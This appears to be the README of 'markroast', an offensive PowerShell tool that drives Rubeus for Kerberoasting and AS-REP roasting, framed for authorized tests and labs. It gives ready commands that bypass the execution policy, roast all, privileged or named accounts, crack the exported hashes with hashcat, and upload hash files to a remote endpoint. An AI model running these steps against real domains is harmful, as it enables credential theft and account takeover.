# markroast

Kerberoasting **and AS-REP roasting** wizard that sits on top of the **real
Rubeus.exe** engine (GhostPack) and turns its output into clean, ranked,
hashcat-ready files. markroast doesn't reimplement TGS ticket request/
extraction — Rubeus already does that reliably — it drives the engine and
adds the part that actually saves time: **splitting RC4 vs AES hashes into
separate files**, since mixing encryption types in one hashcat run silently
wastes time on the mismatched hashes, plus a wizard, a ranked summary, and
optional auto-crack.

> **Requires an actual `Rubeus.exe` binary.** Authorized security testing,
> CTF, and OSCP/HTB lab environments only. Works as **any domain user** — no
> local admin needed, unlike markkatz.

---

## Quick start

```powershell
# Guided mode -- recon first, then pick a scope
powershell -ep bypass -f markroast.ps1 -Wizard

# Quiet recon: list Kerberoastable accounts, no tickets requested
powershell -ep bypass -f markroast.ps1 -Scope stats -RubeusPath C:\Tools\Rubeus.exe

# Roast everything, save results, auto-crack against a wordlist
powershell -ep bypass -f markroast.ps1 -Auto -Scope all -Wordlist rockyou.txt

# Roast one named account
powershell -ep bypass -f markroast.ps1 -Scope user -User svc_vmwaresso

# AS-REP roast -- no valid credentials needed at all, just a domain-joined session
powershell -ep bypass -f markroast.ps1 -Auto -Scope asrep -Wordlist rockyou.txt

# Print the manual Rubeus/hashcat commands and run nothing
powershell -ep bypass -f markroast.ps1 -Man
```

If `-RubeusPath` is omitted, markroast looks for `Rubeus.exe` next to the
script, then on `PATH`.

## Options

| Flag | Purpose |
|------|---------|
| `-Wizard` | Interactive menu: stats-only / all / admincount=1 / single user / AS-REP roast |
| `-Scope <stats\|all\|admin\|user\|asrep>` | Run non-interactively without the menu |
| `-User <samaccountname>` | Required when `-Scope user`; optional single-account filter when `-Scope asrep` |
| `-Auto` | Force non-interactive (implied automatically when stdin isn't a terminal) |
| `-Man` | Print the manual Rubeus/hashcat/transfer commands only; run nothing |
| `-Help`, `-h` | Print usage/scopes/options and exit; works standalone, no engine needed |
| `-RubeusPath <path>` | Path to `Rubeus.exe` |
| `-Json <path>` | Write results to a JSON file: `{ Accounts: [...], ModeFiles: {13100: "...", 19700: "..."}, UploadUrl: "..." }` — the `ModeFiles` map lets an orchestrator (e.g. markad) reconstruct the exact hashcat command per mode without re-deriving filenames itself |
| `-HashFile <base>` | Base name for exported hash files (default `markroast_hashes`) |
| `-Wordlist <path>` | If hashcat is on `PATH`, auto-crack every exported mode file and show cracked passwords in the summary |
| `-UploadUrl <url>` | If hashcat *isn't* available locally (the common case on a Windows target), print a ready-to-paste `iwr -Method Put` command per hash file pointing at this URL (e.g. your `markserve --upload` endpoint) instead of leaving the transfer step to you |
| `-Exam` | Trim low-signal output (hides PwdLastSet) |
| `-NoColor` | Disable ANSI colour |

## Scopes

| Scope | Rubeus command | Use when |
|-------|-----------------|----------|
| `stats` | `kerberoast /stats` | Always start here — free recon: how many accounts, what encryption types, when passwords were last set. No tickets requested, nothing logged as a ticket request. |
| `all` | `kerberoast /nowrap` | Broad sweep once you know it's worth it. |
| `admin` | `kerberoast /ldapfilter:admincount=1 /nowrap` | High-value accounts first — anything with `admincount=1` is protected/privileged. |
| `user` | `kerberoast /user:<name> /nowrap` | You already know the target (e.g. from `setspn -Q */*`). |
| `asrep` | `asreproast /format:hashcat /nowrap` | Accounts with `DontRequirePreauth` set — needs **no valid credentials at all**, just a domain-joined session and a username. Different attack surface from Kerberoasting (SPN accounts); worth trying even when Kerberoasting finds nothing. |

## Why the RC4/AES split matters

Rubeus returns whatever encryption type each account supports — often a mix
in the same run. Hashcat needs a **single mode per run** (`-m 13100` for
Kerberoast RC4, `-m 19600`/`-m 19700` for Kerberoast AES128/256, `-m 18200`
for AS-REP RC4); feed it a file with mixed modes and the mismatched hashes
just sit there un-cracked with no error. Note Kerberoast RC4 and AS-REP RC4
share the same `$krb5...$23$` etype code but need **different** hashcat
modes (13100 vs 18200) — markroast tracks the actual hashcat mode per
account (not just the etype code) so this never gets mixed up. AES AS-REP
hashes don't have a standard widely-supported hashcat mode the way
Kerberoast AES does, so those are flagged as unmapped rather than given a
wrong mode number. markroast:

- Detects each hash's real type from its `$krb5tgs$<N>$` prefix, not by
  trusting the account's advertised `Supported ETypes` (Windows Server 2019+
  DCs always return the account's actual max supported type regardless of
  what you ask for).
- Writes `markroast_hashes.m13100.txt`, `.m19700.txt`, etc. — one file per
  mode, only for modes that actually have hashes.
- Ranks **RC4 first** in the summary — it's orders of magnitude faster to
  crack than AES, so that's where cracking time should go first.

## Notes

- Kerberoasting needs **no privilege** — any authenticated domain account can
  request a TGS for any SPN account. That's the whole point of the attack,
  and why markroast doesn't do the elevation checks markkatz does.
- If parsing finds zero accounts, markroast prints the first lines of the
  raw Rubeus output so you can see what it's actually returning.
- `-Scope stats` costs nothing and reveals a lot before you commit to a full
  roast — password-age and encryption-type info narrows down which accounts
  are worth cracking before you even request a ticket.
- Complements [markkatz](../markkatz) — Kerberoasting needs no admin,
  markkatz's LSASS/SAM/DPAPI dumps need local admin. Use whichever fits your
  current access level.
